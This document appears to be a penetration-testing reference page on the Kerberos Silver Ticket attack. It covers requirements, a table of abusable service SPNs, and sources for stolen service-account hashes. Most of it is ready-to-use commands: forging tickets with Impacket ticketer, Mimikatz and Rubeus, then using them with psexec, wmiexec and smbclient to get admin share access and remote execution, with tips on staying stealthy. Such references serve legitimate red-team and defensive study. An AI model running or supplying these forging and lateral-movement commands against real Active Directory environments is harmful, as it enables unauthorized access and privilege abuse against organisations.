---
title: "Silver Ticket Attack"
description: "Forging a service-scoped Kerberos TGS without touching the KDC — requirements, SPNs, and the Impacket / Mimikatz / Rubeus one-liners."
category_label: "Technique"
---

A **Silver Ticket** is a forged Kerberos **Ticket Granting Service (TGS)** ticket
that grants access to a **specific service** on a target without contacting the
Domain Controller (KDC). Unlike a Golden Ticket it's valid only for the targeted
service, which makes it stealthier and harder to detect. For authorized testing only.

## Requirements

- Domain SID
- Service account NT hash **or** AES128/AES256 key
- Target service SPN
- Target hostname / FQDN
- Username to impersonate (commonly `Administrator`)

## Common service SPNs

| Service | SPN | Access gained | Verification |
|---|---|---|---|
| SMB | `cifs` | File / admin shares | `dir \\target\C$` |
| WinRM | `wsman` | PowerShell Remoting | `Enter-PSSession -ComputerName target` |
| HTTP | `http` | IIS / web apps | Browse the app |
| LDAP | `ldap` | AD LDAP queries | `ldapsearch` |
| MSSQL | `mssqlsvc` | SQL Server | `impacket-mssqlclient` |
| HOST | `host` | Misc host services | Depends |
| RPC | `rpcss` | RPC services | RPC tools |
| Exchange | `exchangeMDB` | Mailbox services | Exchange tools |
| DNS | `dns` | DNS services | DNS queries |
| RDP | `termsrv` | Remote Desktop | `mstsc` |

## Collect required info

```bash
# Domain SID (Windows)
whoami /user
# Domain SID (Linux)
impacket-lookupsid <DOMAIN>/<USER>@<DC_IP> -hashes :<NTLM_HASH>
```

Service-account hash sources: Kerberoasting, secretsdump, Mimikatz, DCSync, LSA secrets.

## Forge (Linux — Impacket)

```bash
# NT hash
ticketer.py -domain <DOMAIN> -domain-sid <SID> -nthash <NTLM> -spn cifs/<FQDN> Administrator
# AES key
ticketer.py -domain <DOMAIN> -domain-sid <SID> -aesKey <AES_KEY> -spn cifs/<FQDN> Administrator
# -> Administrator.ccache
```

## Use it (Linux)

```bash
export KRB5CCNAME=$(pwd)/Administrator.ccache
klist
impacket-smbclient -k -no-pass //<FQDN>/C$
impacket-psexec   -k -no-pass <DOMAIN>/Administrator@<FQDN>
impacket-wmiexec  -k -no-pass <DOMAIN>/Administrator@<FQDN>
impacket-mssqlclient -k -no-pass <FQDN>
```

## Forge (Windows)

```txt
# Mimikatz (RC4 / NTLM) — add /service + /target to make it a SILVER ticket
kerberos::golden /domain:<DOMAIN> /sid:<SID> /target:<FQDN> /service:cifs /rc4:<NTLM> /user:Administrator /ptt
# Mimikatz (AES256)
kerberos::golden /domain:<DOMAIN> /sid:<SID> /target:<FQDN> /service:cifs /aes256:<KEY> /user:Administrator /ptt
```

```powershell
# Rubeus (RC4)
Rubeus.exe silver /service:cifs/<FQDN> /rc4:<NTLM> /sid:<SID> /domain:<DOMAIN> /user:Administrator /ptt
# Rubeus (AES256)
Rubeus.exe silver /service:cifs/<FQDN> /aes256:<KEY> /sid:<SID> /domain:<DOMAIN> /user:Administrator /ptt
```

## Cleanup

```txt
kerberos::purge      # Mimikatz
klist purge          # Windows
unset KRB5CCNAME     # Linux
```

## Tips

- A Silver Ticket only grants access to the **specified service**.
- The DC isn't contacted during auth → relatively stealthy.
- `cifs` is the most commonly abused SPN (admin file-share access).
- Confirm the service account actually owns the target SPN before forging.
- Always verify with `klist` before authenticating.
